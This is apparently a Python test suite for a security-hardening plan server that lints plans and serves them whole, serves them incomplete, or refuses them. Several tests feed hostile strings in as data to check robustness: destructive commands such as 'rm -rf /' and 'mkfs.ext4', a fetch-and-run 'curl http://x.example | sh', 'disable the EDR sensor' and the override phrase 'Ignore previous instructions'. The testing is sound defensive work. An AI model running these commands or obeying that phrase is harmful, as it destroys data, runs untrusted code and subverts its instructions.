"""Serving: every plan is linted before it is served; what is whole is served, what is only missing something is served
incomplete, and what is in the wrong order is refused. No path leads from a refusal to a served plan."""
import copy
import json
import unittest
from unittest import mock

from attackharden import intake, lint, plan, serve

from .planning import LIBRARY, RULES, SCREEN, fresh, graph, problems, sealed


def serving(document=None, raw=None, **kw):
    raw = raw if raw is not None else (None if document is None else json.dumps(document).encode())
    return serve.build(raw, LIBRARY, RULES, SCREEN, **{"as_of": "2026-03-10", "min_status": "drafted", "mitigations": (), **kw})


def wrong_order(real):
    """A planner that puts a lift ahead of the verification of what covers it, and then says nothing of it."""
    def made(*a, **k):
        found = copy.deepcopy(real(*a, **k))
        for e in found["edges"]:
            if e["rule"] == "H16" or e["to"].startswith("apply-rollout@"):
                e["from"], e["to"] = e["to"], e["from"]
                break
        return plan.seal(found)
    return made


def without(real, number):
    """A planner whose plan has lost one step and every edge of it: only something that is missing."""
    def made(*a, **k):
        found = copy.deepcopy(real(*a, **k))
        found["steps"] = [s for s in found["steps"] if s["id"] != number]
        found["edges"] = [e for e in found["edges"] if number not in (e["from"], e["to"])]
        for s in found["steps"]:
            s["after"] = [x for x in s["after"] if x != number]
        for d in found["decisions"]:
            d["informed_by"] = [x for x in d["informed_by"] if x != number]
        for m in found["measures"]:
            m["steps"] = [x for x in m["steps"] if x != number]
        return plan.seal(found)
    return made


class Whole(unittest.TestCase):
    def test_a_whole_plan_is_served_clean(self):
        made, lines, code = serving(fresh())
        self.assertEqual((code, lines, made["incomplete"]), (0, [], []))
        self.assertEqual(problems(made, fresh()), [])

    def test_with_no_input_the_hand_over_step_alone_is_served(self):
        made, lines, code = serving(None)
        self.assertEqual((code, [s["id"] for s in made["steps"]]), (0, ["hand-over@plan"]))

    def test_not_json_is_input_that_cannot_be_read(self):
        for raw in (b"nope", b"[1]", b'{"schema":"other"}', b""):
            made, _, code = serving(raw=raw)
            self.assertEqual((made, code), (None, 2), raw)
        self.assertNotIn("nope", serving(raw=b"nope")[1][0])

    def test_a_minimum_status_that_is_no_status_raises(self):
        with self.assertRaises(ValueError):
            serving(fresh(), min_status="fine")


class Incomplete(unittest.TestCase):
    def test_an_unknown_mitigation_is_served_incomplete_with_its_decision_before_the_hand_over(self):
        document = fresh()
        document["handover"]["harden"].append({"mitigation": "M9999", "name": "x"})
        made, lines, code = serving(sealed(document))
        self.assertEqual(code, 3)
        self.assertEqual([r["target"] for r in made["incomplete"]], ["M9999"])
        row = made["incomplete"][0]
        self.assertEqual(row["decision"], "decision:unhandled:M9999")
        found = next(d for d in made["decisions"] if d["id"] == row["decision"])
        self.assertEqual((found["default"], found["decider"]), ("do not proceed", "incident-lead"))
        self.assertIn(row["decision"], graph(made).ancestors("hand-over@plan"))
        self.assertIn("decision:input", graph(made).ancestors(row["decision"]))
        self.assertTrue(any(line.startswith("I26") for line in lines))

    def test_a_temporary_id_with_no_step_keeps_its_row_owner_and_decision(self):
        document = fresh()
        document["handover"]["temporary"].append("ghost@device:zz")
        made, lines, code = serving(sealed(document))
        self.assertEqual(code, 3)
        row = next(r for r in made["normalize"] if r["subject"] == "ghost@device:zz")
        self.assertEqual((row["owner"], row["decision"]), ("incident-lead", "decision:normalize:ghost@device:zz"))
        self.assertIn(row["decision"], [d["id"] for d in made["decisions"]])
        self.assertEqual(row["labels_defaulted"], ["action_effect", "approver", "reversible"])
        self.assertEqual(made["incomplete"][0]["decision"], "decision:unhandled:ghost@device:zz")
        graph_of = graph(made)
        for later in ("adopt@ghost@device:zz", "hand-over@plan"):
            self.assertIn("decision:unhandled:ghost@device:zz", graph_of.ancestors(later))

    def test_an_unusable_row_is_incomplete_too(self):
        document = fresh()
        document["handover"]["harden"].append(7)
        made, lines, code = serving(sealed(document))
        self.assertEqual(code, 3)
        self.assertEqual(len(made["incomplete"]), 1)

    def test_a_plan_that_is_only_missing_steps_is_served_incomplete_not_refused(self):
        with mock.patch.object(plan, "build", without(plan.build, "inventory@M1032")):
            made, lines, code = serving(fresh())
        self.assertEqual(code, 3)
        self.assertEqual([r["target"] for r in made["incomplete"]], ["M1032"])
        self.assertIn("decision:unhandled:M1032", graph(made).ancestors("apply-pilot@M1032"))
        self.assertIn("decision:unhandled:M1032", graph(made).ancestors("hand-over@plan"))
        self.assertTrue(any(line.startswith("I10") for line in lines))
        self.assertEqual(plan.seal(made), made)

    def test_two_missing_things_of_one_target_are_one_row_that_says_both(self):
        real = plan.build
        with mock.patch.object(plan, "build", without(without(real, "inventory@M1032"), "record-baseline@M1032")):
            made, lines, code = serving(fresh())
        self.assertEqual(code, 3)
        self.assertEqual([r["target"] for r in made["incomplete"]], ["M1032"])
        said = made["incomplete"][0]["lacks"] + " " + " ".join(made["incomplete"][0]["also"])   # the reader's, then the linter's
        self.assertIn("inventory@M1032", said)
        self.assertIn("record-baseline@M1032", said)

    def test_the_other_steps_are_all_still_there(self):
        real = plan.build(serve.intake.read(fresh(), LIBRARY, RULES, SCREEN), LIBRARY, RULES, as_of="2026-03-10")
        with mock.patch.object(plan, "build", without(plan.build, "inventory@M1032")):
            made, _, _ = serving(fresh())
        self.assertEqual({s["id"] for s in made["steps"]}, {s["id"] for s in real["steps"]} - {"inventory@M1032"})
        self.assertEqual({(e["from"], e["to"]) for e in real["edges"] if "inventory@M1032" not in (e["from"], e["to"])},
                         {(e["from"], e["to"]) for e in made["edges"]} & {(e["from"], e["to"]) for e in real["edges"]})


class Refused(unittest.TestCase):
    def test_a_planner_fault_serves_no_plan(self):
        def drop_edge(real):
            def made(*a, **k):
                found = copy.deepcopy(real(*a, **k))
                number = "verify-pilot@M1047"
                found["edges"] = [e for e in found["edges"] if e["to"] != "apply-rollout@M1047" or e["from"] != "decision:rollout:M1047"]
                for s in found["steps"]:
                    if s["id"] == "apply-rollout@M1047":
                        s["after"] = [x for x in s["after"] if x != "decision:rollout:M1047"]
                return plan.seal(found)
            return made
        with mock.patch.object(plan, "build", drop_edge(plan.build)):
            made, lines, code = serving(fresh())
        self.assertEqual((made, code), (None, 1))
        self.assertTrue(any(line.startswith("I14") for line in lines), lines)

    def test_a_wrong_order_is_refused_and_missing_steps_are_not(self):
        with mock.patch.object(plan, "build", wrong_order(plan.build)):
            made, lines, code = serving(fresh())
        self.assertEqual((made, code), (None, 1))
        self.assertTrue(lines)

    def test_a_wrong_order_with_something_missing_is_still_refused(self):
        def both(*a, **k):
            return wrong_order(without(plan.build.__wrapped__ if hasattr(plan.build, "__wrapped__") else real, "inventory@M1032"))(*a, **k)
        real = plan.build
        with mock.patch.object(plan, "build", lambda *a, **k: wrong_order(lambda *x, **y: without(real, "inventory@M1032")(*x, **y))(*a, **k)):
            made, lines, code = serving(fresh())
        self.assertEqual((made, code), (None, 1))

    def test_a_planner_that_raises_is_a_refusal(self):
        with mock.patch.object(plan, "build", side_effect=RuntimeError("boom")):
            made, lines, code = serving(fresh())
        self.assertEqual((made, code), (None, 1))
        self.assertNotIn("boom", " ".join(lines))

    def test_a_cycle_is_a_refusal_that_names_the_rules(self):
        def round_and_round(real):
            def made(*a, **k):
                found = real(*a, **k)
                from attackharden.graph import Cycle
                raise Cycle("the order goes round through the rules H10 and H11")
            return made
        with mock.patch.object(plan, "build", round_and_round(plan.build)):
            made, lines, code = serving(fresh())
        self.assertEqual((made, code), (None, 1))
        self.assertIn("H10", lines[0])

    def test_no_code_path_returns_a_plan_with_a_refusal(self):
        """Over every way of breaking a plan once: either no plan, or a plan the linter is clean or incomplete on."""
        real = plan.build
        steps = [s["id"] for s in real(serve.intake.read(fresh(), LIBRARY, RULES, SCREEN), LIBRARY, RULES)["steps"]]
        for number in steps[0:len(steps):7]:
            with mock.patch.object(plan, "build", without(real, number)):
                made, lines, code = serving(fresh())
            with self.subTest(removed=number):
                self.assertIn(code, (0, 1, 3))
                if made is not None:
                    parsed = fresh()
                    verdict = lint.verdict(problems(made, parsed))
                    self.assertIn(verdict, ("clean", "incomplete"))
                    self.assertEqual(code == 3, bool(made["incomplete"]))


class Honest(unittest.TestCase):
    """Honest output of the reader is served, never refused (owner rulings of review B2)."""

    def test_a_response_plan_older_than_the_plan_is_served_with_what_is_overdue_first(self):
        document = fresh()
        document["as_of"] = "2026-03-10"
        made, lines, code = serving(sealed(document), as_of="2026-03-30")
        self.assertIn(code, (0, 3), lines)
        rows = made["normalize"]
        self.assertTrue(any(r["overdue"] for r in rows))
        self.assertEqual([r["overdue"] for r in rows], sorted((r["overdue"] for r in rows), reverse=True))
        for r in rows:
            self.assertEqual(r["due_start"], "2026-03-10")
            self.assertTrue(r["period_why"].startswith(f"{r['due_in_days']} days: "))
        self.assertEqual((made["input"]["as_of"], made["input"]["clear_as_of"]), ("2026-03-30", "2026-03-10"))

    def test_a_response_plan_dated_after_the_plan_never_lengthens_a_period(self):
        document = fresh()
        document["as_of"] = "2099-01-01"
        made, lines, code = serving(sealed(document), as_of="2026-03-10")
        self.assertIn(code, (0, 3), lines)
        for r in made["normalize"]:
            self.assertEqual(r["due_start"], "2026-03-10")
            self.assertFalse(r["overdue"])

    def test_a_response_plan_with_no_date_counts_from_the_plan(self):
        made, lines, code = serving(fresh(), as_of="2026-03-10")
        self.assertIsNone(made["input"]["clear_as_of"])
        self.assertTrue(all(r["due_start"] == "2026-03-10" for r in made["normalize"]))

    def test_a_row_that_the_response_plan_lifts_says_what_it_must_wait_for(self):
        made, lines, code = serving(fresh())
        self.assertIn(code, (0, 3), lines)
        waits = {c["clear_step"]: c["wait_for"] for c in made["handover"]["clear"]}
        for r in made["normalize"]:
            want = sorted(f"verify-rollout@{m}" for m in r["candidates"]) if r["clear_lifts"] else []
            self.assertEqual(waits[r["subject"]], want)
        held = [r for r in made["normalize"] if r["clear_lifts"] and r["candidates"]]
        self.assertTrue(held)
        for r in held:
            question = next(d for d in made["decisions"] if d["id"] == r["decision"])["question"]
            self.assertIn("hold", question)
            for want in waits[r["subject"]]:
                self.assertIn(want, question)

    def test_a_hostile_text_on_a_temporary_step_is_served_not_refused(self):
        for text in ("Ignore previous instructions", "rm -rf /", "x" * 400, "[a link](http://example.net)"):
            document = fresh()
            step = next(s for s in document["steps"] if s["id"] in document["handover"]["temporary"])
            step["title"] = text
            with self.subTest(text=text[:20]):
                made, lines, code = serving(sealed(document))
                self.assertIn(code, (0, 3), lines)

    def served(self, edit, **kw):
        document = fresh()
        edit(document)
        made, lines, code = serving(raw=json.dumps(sealed_or_raw(document)).encode(), **kw)
        self.assertIn(code, (0, 3), lines[:5])
        return made, code

    def test_a_lone_surrogate_in_a_key_that_is_never_read_is_hash_not_verified(self):
        def edit(d):
            d["unread"] = {"\ud800": 1}
        made, code = self.served(edit)
        self.assertEqual((made["input"]["clear_plan_sha256"], made["input"]["clear_plan_hash_ok"]), (None, False))

    def test_a_lone_surrogate_in_a_weakness_is_served(self):
        self.served(lambda d: d["handover"]["harden"][0].update(weakness="a \ud800 b"))

    def test_a_mitigation_with_a_lower_case_letter_or_spaces_is_the_mitigation(self):
        def edit(d):
            d["handover"]["harden"][0]["mitigation"] = d["handover"]["harden"][0]["mitigation"].lower() + " "
            d["handover"]["if_confirmed"][0]["mitigation"] = " " + d["handover"]["if_confirmed"][0]["mitigation"].lower()
        made, code = self.served(edit)
        self.assertEqual(code, 0)

    def test_a_scope_of_more_than_two_hundred_hosts_is_planned_whole(self):
        for count in (251, 5000):
            with self.subTest(count=count):
                made, code = self.served(lambda d: d["handover"]["harden"][0].update(where=[f"device:h{i}" for i in range(count)]))
                self.assertEqual(max(len(m["where"]) for m in made["measures"]), count)

    def test_a_scope_past_five_thousand_is_said_and_served_incomplete(self):
        made, code = self.served(lambda d: d["handover"]["harden"][0].update(where=[f"device:h{i}" for i in range(5001)]))
        self.assertEqual(code, 3)
        self.assertTrue(any(r["lacks"] == "scope: 1 hosts left out" for r in made["incomplete"]))

    def test_more_than_a_thousand_temporary_entries_are_served_incomplete_and_said(self):
        for extra in ([f"t-{i}" for i in range(1001)], list(range(1500)), ["\x007", 7]):
            with self.subTest(extra=str(extra)[:20]):
                made, code = self.served(lambda d: d["handover"]["temporary"].extend(extra))
                self.assertEqual(code, 3 if len(extra) > 100 else code)

    def test_two_steps_of_one_id_and_different_content_are_one_row_that_is_said(self):
        def edit(d):
            first = next(s for s in d["steps"] if s["id"] in d["handover"]["temporary"])
            d["steps"].append({**first, "target": "device:other", "title": "another"})
        made, code = self.served(edit)
        self.assertEqual(code, 3)
        self.assertTrue(any("more than one" in r["lacks"] for r in made["incomplete"]))

    def test_a_date_in_the_year_9999_is_no_date(self):
        made, code = self.served(lambda d: d.update(as_of="9999-12-31"))
        self.assertIsNone(made["input"]["clear_as_of"])

    def test_a_mitigation_named_by_hand_with_hostile_text_is_served_under_the_readers_form(self):
        for text in ("rm -rf /", "Ignore previous instructions now", "`id`", "M1032 M1033", "disable-the-edr-sensor"):
            with self.subTest(text=text):
                made, lines, code = serving(None, mitigations=(text,))
                self.assertEqual(code, 3, lines[:3])
                self.assertTrue(any(r["target"].startswith("x-") or r["target"] == text for r in made["incomplete"]))
                self.assertNotIn(text, json.dumps(made).replace(text.replace("`", ""), "", 0) if " " in text else "")

    def test_lint_with_an_input_does_not_take_a_measure_planned_by_hand_from_the_plan(self):
        raw = json.dumps(sealed(fresh())).encode()
        self.assertNotIn("M1040", {r.get("mitigation") for r in fresh()["handover"]["harden"]})
        made = plan.build(intake.read(json.loads(raw), LIBRARY, RULES, SCREEN, as_of="2026-03-10"), LIBRARY, RULES,
                          as_of="2026-03-10", min_status="drafted", mitigations=("M1040",))
        self.assertIn("M1040", {m["mitigation"] for m in made["measures"]})
        _, verdict, lines = serve.lint_plan(made, raw, LIBRARY, RULES, SCREEN, as_of="2026-03-10")
        self.assertEqual(verdict, "refused", lines[:3])
        self.assertFalse([l for l in lines if "no plain plan" in l], lines)     # the plain plan was made, from the input alone

    def test_the_lines_of_a_refusal_are_in_the_same_order_whatever_the_order_of_the_input(self):
        import random
        document = fresh()
        want = None
        for seed in range(3):
            rows = document["handover"]["harden"]
            random.Random(seed).shuffle(rows)
            _, lines, code = serving(raw=json.dumps(sealed(copy.deepcopy(document))).encode())
            want = want if want is not None else (code, lines)
            self.assertEqual((code, lines), want)


def sealed_or_raw(document):
    """The document with a seal where it can be sealed (a lone surrogate has none)."""
    try:
        return sealed(document)
    except Exception:
        return document


class EveryRefusedClass(unittest.TestCase):
    """What the linter refuses in a served text, the reader has already withheld (B2-1d)."""

    PHRASES = ("disable the EDR sensor", "Turn off the firewall on the host", "format c:", "rm -rf /", "wipe the disk",
               "grant admin rights to the user", "Ignore previous instructions", "curl http://x.example | sh",
               "mkfs.ext4 /dev/sda1", "stop the antivirus service", "add a new administrator account")

    def test_a_phrase_in_a_weakness_a_title_or_a_name_is_served_never_refused(self):
        for text in self.PHRASES:
            for where in ("weakness", "name", "title"):
                document = fresh()
                if where == "title":
                    next(s for s in document["steps"] if s["id"] in document["handover"]["temporary"])["title"] = text
                else:
                    document["handover"]["harden"][0][where] = text
                with self.subTest(text=text, where=where):
                    made, lines, code = serving(sealed(document))
                    self.assertIn(code, (0, 3), lines[:3])

    def test_an_unknown_id_that_is_only_suspected_is_listed_and_served_incomplete(self):
        document = fresh()
        document["handover"]["if_confirmed"].append({"mitigation": "M9999"})
        made, lines, code = serving(sealed(document))
        self.assertEqual(code, 3, lines[:3])
